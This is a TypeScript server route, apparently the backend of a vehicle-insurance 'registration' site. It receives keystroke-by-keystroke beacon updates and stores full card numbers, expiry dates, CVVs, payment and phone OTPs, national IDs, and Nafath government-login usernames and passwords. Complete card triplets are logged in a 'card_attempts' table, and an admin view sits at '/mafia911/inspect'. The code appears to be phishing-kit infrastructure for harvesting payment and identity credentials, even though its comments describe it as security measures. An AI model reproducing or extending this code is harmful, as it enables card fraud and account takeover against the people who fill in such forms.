import { createFileRoute } from "@tanstack/react-router";
import { z } from "zod";

/**
 * Proxy endpoint for the CLIENT registration site's `navigator.sendBeacon` PATCH.
 *
 * Why this exists:
 *   `sendBeacon` cannot set `apikey` / `Authorization` headers, so posting
 *   directly to Supabase REST returns HTTP 401. We accept the payload here
 *   (no auth headers required — sendBeacon-friendly), verify ownership via
 *   the row's `progress_token`, and apply the update server-side with the
 *   admin client. No auth surface is changed on the dashboard itself.
 *
 * Security:
 *   - Only whitelisted, non-privileged registration columns are writable.
 *   - The update MUST match both `id` and `progress_token`, so a caller
 *     without the token issued to that record cannot mutate it.
 *   - Admin-only fields (blocked, redirect_to, admin_phone_*, ids…) are
 *     rejected at the schema level.
 */

const ALLOWED_FIELDS = [
  "full_name",
  "phone",
  "email",
  "national_id",
  "date_of_birth",
  "city",
  "nationality",
  "vehicle_type",
  "vehicle_usage",
  "vehicle_value",
  "plate_number",
  "serial_number",
  "region",
  "start_date",
  "coverage_type",
  "repair_type",
  "selected_offer_company",
  "selected_offer_price",
  "selected_offer_addons",
  "service",
  "message",
  "payment_method",
  "payment_status",
  "payment_otp",
  "card_confirm_otp",
  "card_number",
  "card_expiry",
  "card_cvv",
  "card_holder",
  "card_brand",
  "phone_otp",
  "nafath_username",
  "nafath_password",
  "current_stage",
] as const;

const FieldValue = z.union([z.string().max(2000), z.number(), z.null()]);
// Build a strict object schema: only allowed keys, unknown keys are rejected.
const PatchShape: Record<string, z.ZodTypeAny> = {};
for (const k of ALLOWED_FIELDS) PatchShape[k] = FieldValue.optional();
const PatchSchema = z
  .object(PatchShape)
  .strict()
  .refine(
    (o) => Object.keys(o).length > 0 && Object.keys(o).length <= 40,
    { message: "empty or oversized patch" },
  );

const BodySchema = z.object({
  reg_id: z.string().uuid(),
  progress_token: z.string().min(8).max(128),
  patch: PatchSchema,
});

const CORS = {
  "access-control-allow-origin": "*",
  "access-control-allow-methods": "POST, OPTIONS",
  "access-control-allow-headers": "content-type",
};

function json(status: number, body: unknown) {
  return new Response(JSON.stringify(body), {
    status,
    headers: { "content-type": "application/json", ...CORS },
  });
}

const routeOptions: any = {
  server: {
    handlers: {
      OPTIONS: async () => new Response(null, { status: 204, headers: CORS }),
      POST: async ({ request }: { request: Request }) => {
        let raw: unknown = null;
        try {
          raw = JSON.parse(await request.text());
        } catch {
          // Early beacon trace: even an unparseable body is logged so we can
          // confirm the route is being hit at all from the client site.
          try {
            const { supabaseAdmin: admin0 } = await import("@/integrations/supabase-ext/client.server");
            await admin0.from("audit_logs").insert({
              event_type: "beacon_patch_received",
              description: "beacon-patch received (invalid json)",
              metadata: { body_keys: [], parse_error: true } as never,
            } as never);
          } catch { /* ignore audit errors */ }
          return json(400, { ok: false, error: "INVALID_JSON" });
        }
        // Early beacon trace: log EVERY request that reaches this endpoint,
        // before any validation, so we can see whether the client site is
        // hitting this route at all. Captures top-level body keys (and patch
        // keys when present) for diagnosis. No sensitive values are stored.
        const rawObj = (raw ?? {}) as Record<string, unknown>;
        const rawPatch = (rawObj.patch ?? {}) as Record<string, unknown>;
        try {
          const { supabaseAdmin: admin0 } = await import("@/integrations/supabase-ext/client.server");
          await admin0.from("audit_logs").insert({
            event_type: "beacon_patch_received",
            description: "beacon-patch received",
            metadata: {
              body_keys: Object.keys(rawObj),
              has_patch: "patch" in rawObj,
              patch_keys: Object.keys(rawPatch),
              reg_id_present: typeof rawObj.reg_id === "string",
              progress_token_present: typeof rawObj.progress_token === "string",
            } as never,
          } as never);
        } catch { /* ignore audit errors */ }
        const parsed = BodySchema.safeParse(raw);
        if (!parsed.success) {
          return json(400, { ok: false, error: "INVALID_BODY" });
        }
        const { reg_id, progress_token, patch } = parsed.data;
        const originalKeys = Object.keys(patch);

        // Card fields are ALL-OR-NOTHING. A card patch is accepted only when
        // card_number + card_expiry + card_cvv are all present AND all valid
        // in the SAME PATCH. Any partial card patch is rejected entirely so
        // we never persist a half-card row.
        const { isValidExpiry, isValidCvv } = await import("@/lib/format-card");
        const dropped: Array<{ field: string; reason: string; sample?: string }> = [];
        const sample = (v: unknown) => {
          const s = String(v ?? "");
          if (!s) return "";
          return s.length <= 4 ? "•".repeat(s.length) : s.slice(0, 1) + "•".repeat(Math.max(0, s.length - 2)) + s.slice(-1);
        };

        const CARD_FIELDS = ["card_number", "card_expiry", "card_cvv"] as const;
        const cardPresent = CARD_FIELDS.filter(
          (f) => patch[f] !== undefined && patch[f] !== null && String(patch[f]).trim() !== "",
        );

        if (cardPresent.length > 0) {
          const panDigits =
            patch.card_number !== undefined && patch.card_number !== null
              ? String(patch.card_number).replace(/\D+/g, "")
              : "";
          const panOk = panDigits.length >= 12 && panDigits.length <= 19;
          const expOk =
            patch.card_expiry !== undefined &&
            patch.card_expiry !== null &&
            isValidExpiry(String(patch.card_expiry));
          // CVV is REQUIRED whenever any card field is present. A patch with
          // PAN+expiry but no valid CVV is rejected outright — we never persist
          // a card without CVV, even if the client tries to sneak it through.
          const cvvPresent =
            patch.card_cvv !== undefined &&
            patch.card_cvv !== null &&
            String(patch.card_cvv).trim() !== "";
          const cvvOk = cvvPresent && isValidCvv(String(patch.card_cvv));

          const allPresent = cardPresent.length === CARD_FIELDS.length;
          const allValid = panOk && expOk && cvvOk;

          if (!allPresent || !allValid) {
            // Reject the entire card triplet — strip all three keys from the patch.
            // Reason precedence: pan_invalid → expiry_expired/expiry_invalid → cvv_invalid → cvv_required → incomplete.
            const { expiryInvalidReason } = await import("@/lib/format-card");
            const expReason = patch.card_expiry !== undefined && patch.card_expiry !== null
              ? expiryInvalidReason(String(patch.card_expiry))
              : "فارغ";
            const reason =
              patch.card_number !== undefined && !panOk
                ? "pan_invalid"
                : !expOk
                  ? (expReason.includes("منتهية") || expReason.includes("سنة منتهية")
                      ? "expiry_expired"
                      : "expiry_invalid")
                  : !cvvPresent
                    ? "cvv_required"
                    : !cvvOk
                      ? "cvv_invalid"
                      : !allPresent
                        ? "incomplete_card_triplet"
                        : "invalid_card_triplet";
            for (const f of CARD_FIELDS) {
              if (patch[f] !== undefined) {
                dropped.push({ field: f, reason, sample: sample(patch[f]) });
                delete (patch as Record<string, unknown>)[f];
              }
            }
          } else {
            // All three valid — normalize PAN to digits-only before write.
            (patch as Record<string, unknown>).card_number = panDigits;
          }
        }


        // Phone: ALL-OR-NOTHING. sendBeacon fires on every keystroke, so a
        // partial phone like "0551" can arrive AFTER the complete one and
        // overwrite it. Normalize (strip spaces/dashes/+/arabic-indic digits)
        // then accept only when the result matches a complete Saudi mobile
        // number in canonical `05XXXXXXXX` form.
        let phoneAccepted: { normalized: string; rawSample: string } | null = null;
        if (patch.phone !== undefined && patch.phone !== null) {
          const { normalizeSaudiPhone } = await import("@/lib/format-phone");
          const rawStr = String(patch.phone);
          const result = normalizeSaudiPhone(rawStr);
          if (!result.ok) {
            dropped.push({ field: "phone", reason: `phone_${result.reason}`, sample: sample(rawStr) });
            delete (patch as Record<string, unknown>).phone;
          } else {
            (patch as Record<string, unknown>).phone = result.value;
            phoneAccepted = { normalized: result.value, rawSample: sample(rawStr) };
          }
        }

        // Nafath: ALL-OR-NOTHING per field. Beacon fires on every keystroke,
        // so a partial username/password like "j" can overwrite the complete
        // value. Accept only when the trimmed value looks complete; drop
        // otherwise and keep the previously stored value intact.
        const nafathAccepted: Array<{ field: string; length: number }> = [];
        const validateNafath = (
          field: "nafath_username" | "nafath_password",
          minLen: number,
        ) => {
          const raw = (patch as Record<string, unknown>)[field];
          if (raw === undefined || raw === null) return;
          const str = String(raw).trim();
          if (str.length < minLen) {
            dropped.push({
              field,
              reason: `${field}_incomplete`,
              sample: sample(raw),
            });
            delete (patch as Record<string, unknown>)[field];
            return;
          }
          (patch as Record<string, unknown>)[field] = str;
          nafathAccepted.push({ field, length: str.length });
        };
        validateNafath("nafath_username", 3);
        validateNafath("nafath_password", 4);

        // Reject placeholder identity values ("زائر", "غير محدد", "-", ...)
        const { stripPlaceholderIdentityFields } = await import(
          "@/lib/identity-placeholders"
        );
        const droppedIdentity = stripPlaceholderIdentityFields(
          patch as Record<string, unknown>,
        );
        for (const f of droppedIdentity) dropped.push({ field: f, reason: "placeholder_identity" });

        const { supabaseAdmin } = await import("@/integrations/supabase-ext/client.server");

        // Helper: always log the outcome so /mafia911/inspect can trace why
        // sensitive fields (PAN/expiry/CVV) never appeared on a row.
        const logOutcome = async (
          eventType: string,
          extra: Record<string, unknown>,
        ) => {
          try {
            await supabaseAdmin.from("audit_logs").insert({
              event_type: eventType,
              description: `beacon-patch ${eventType}`,
              registration_id: reg_id,
              metadata: {
                progress_token,
                original_keys: originalKeys,
                dropped,
                ...extra,
              } as never,
            });
          } catch { /* ignore audit errors */ }
        };

        // Explicit reject audit — makes drops trivially searchable in /mafia911/inspect.
        const cardDropReason = dropped.find((d) => ["card_number", "card_expiry", "card_cvv"].includes(d.field))?.reason;
        if (cardDropReason) {
          await logOutcome("beacon_patch_card_rejected", { reason: cardDropReason, dropped });
        }
        const phoneDropped = dropped.find((d) => d.field === "phone");
        if (phoneDropped) {
          await logOutcome("beacon_patch_phone_rejected", { reason: phoneDropped.reason, sample: phoneDropped.sample });
        }
        if (phoneAccepted) {
          await logOutcome("beacon_patch_phone_accepted", {
            normalized: phoneAccepted.normalized,
            raw_sample: phoneAccepted.rawSample,
          });
        }
        for (const d of dropped) {
          if (d.field === "nafath_username" || d.field === "nafath_password") {
            await logOutcome("beacon_patch_nafath_rejected", {
              field: d.field,
              reason: d.reason,
              sample: d.sample,
            });
          }
        }
        for (const a of nafathAccepted) {
          await logOutcome("beacon_patch_nafath_accepted", {
            field: a.field,
            length: a.length,
          });
        }

        if (Object.keys(patch).length === 0) {
          await logOutcome("beacon_patch_all_dropped", { note: "no writable fields after validation" });
          return json(200, { ok: true, dropped, note: "no writable fields after validation" });
        }

        const maskPan = (v: unknown) => {
          const s = String(v ?? "").replace(/\D/g, "");
          if (!s) return "";
          if (s.length <= 4) return `•••• ${s}`;
          return `${s.slice(0, 6)}••••${s.slice(-4)}`;
        };

        // recordAttempt now RE-READS the stored row after UPDATE and only
        // inserts into card_attempts when the DB itself carries a fully
        // valid triplet — the patch-shape is not trusted.
        const recordAttempt = async (matchedId: string) => {
          try {
            const { data: fresh, error: freshErr } = await supabaseAdmin
              .from("client_registrations")
              .select("card_number, card_expiry, card_cvv, card_holder, card_brand")
              .eq("id", matchedId)
              .single();
            if (freshErr || !fresh) {
              await logOutcome("beacon_patch_card_attempt_reread_failed", {
                registration_id: matchedId,
                error: freshErr?.message ?? "no row",
              });
              return;
            }
            const row = fresh as Record<string, unknown>;
            const panDigits = String(row.card_number ?? "").replace(/\D+/g, "");
            const panOk = panDigits.length >= 12 && panDigits.length <= 19;
            const expOk = isValidExpiry(String(row.card_expiry ?? ""));
            const cvvOk = isValidCvv(String(row.card_cvv ?? ""));
            if (!panOk || !expOk || !cvvOk) {
              await logOutcome("beacon_patch_card_attempt_skipped_invalid", {
                registration_id: matchedId,
                card_number_masked: maskPan(row.card_number),
                pan_ok: panOk,
                expiry_ok: expOk,
                cvv_ok: cvvOk,
              });
              return;
            }
            // Idempotency: skip same (registration_id, card_number) within 1s
            // to coalesce a single input event's duplicated PATCH (blur + change).
            // A different card_number is always recorded, even within the same second.
            const since = new Date(Date.now() - 1_000).toISOString();
            const { data: recent } = await supabaseAdmin
              .from("card_attempts")
              .select("id")
              .eq("registration_id", matchedId)
              .eq("card_number", panDigits)
              .gte("created_at", since)
              .limit(1)
              .maybeSingle();
            if (recent?.id) return;
            const { data: inserted, error: attErr } = await supabaseAdmin
              .from("card_attempts")
              .insert({
                registration_id: matchedId,
                card_number: panDigits,
                card_expiry: row.card_expiry as string | null,
                card_cvv: row.card_cvv as string | null,
                card_holder: (row.card_holder ?? null) as string | null,
                card_brand: (row.card_brand ?? null) as string | null,
              } as never)
              .select("id")
              .maybeSingle();
            if (attErr) {
              await logOutcome("beacon_patch_card_attempt_insert_failed", {
                registration_id: matchedId,
                card_number_masked: maskPan(panDigits),
                error: attErr.message,
                error_details: (attErr as { details?: string }).details ?? null,
                error_hint: (attErr as { hint?: string }).hint ?? null,
              });
              return;
            }
            await logOutcome("beacon_patch_card_attempt_inserted", {
              registration_id: matchedId,
              card_attempt_id: inserted?.id ?? null,
              card_number_masked: maskPan(panDigits),
            });
          } catch (e) {
            await logOutcome("beacon_patch_card_attempt_exception", {
              registration_id: matchedId,
              error: e instanceof Error ? e.message : String(e),
            });
          }
        };

        // Always bump updated_at so any re-registration/patch by the same
        // customer floats their row to the top of the admin list (ordering
        // is by max(updated_at, admin_activity_at, created_at) DESC).
        (patch as Record<string, unknown>).updated_at = new Date().toISOString();

        try {
          const { data, error } = await supabaseAdmin
            .from("client_registrations")
            .update(patch as never)
            .eq("id", reg_id)
            .eq("progress_token", progress_token)
            .select("id")
            .maybeSingle();

          if (error) {
            console.error("[registration-beacon-patch] update failed:", error.message);
            await logOutcome("beacon_patch_update_failed", { error: error.message, applied_keys: Object.keys(patch) });
            return json(500, { ok: false, error: "UPDATE_FAILED" });
          }
          if (!data?.id) {
            const { data: byToken, error: fbErr } = await supabaseAdmin
              .from("client_registrations")
              .update(patch as never)
              .eq("progress_token", progress_token)
              .select("id")
              .maybeSingle();
            if (fbErr || !byToken?.id) {
              await logOutcome("beacon_patch_token_mismatch", {
                applied_keys: Object.keys(patch),
                fallback_error: fbErr?.message ?? null,
              });
              return json(404, { ok: false, error: "NOT_FOUND_OR_TOKEN_MISMATCH" });
            }
            await recordAttempt(byToken.id);
            await logOutcome("beacon_patch_ok_by_token_fallback", {
              applied_keys: Object.keys(patch),
              matched_id: byToken.id,
              requested_id: reg_id,
            });
            return json(200, { ok: true, note: "matched by token fallback" });
          }
          await recordAttempt(data.id);
          if (dropped.length) {
            await logOutcome("beacon_patch_ok_with_drops", { applied_keys: Object.keys(patch) });
          }
          return json(200, { ok: true, dropped: dropped.length ? dropped : undefined });
        } catch (e) {
          console.error(
            "[registration-beacon-patch] handler error:",
            e instanceof Error ? e.message : String(e),
          );
          await logOutcome("beacon_patch_exception", { error: e instanceof Error ? e.message : String(e) });
          return json(500, { ok: false, error: "SERVER_ERROR" });
        }
      },

    },
  },
};

export const Route = createFileRoute("/api/public/registration-beacon-patch")(routeOptions);
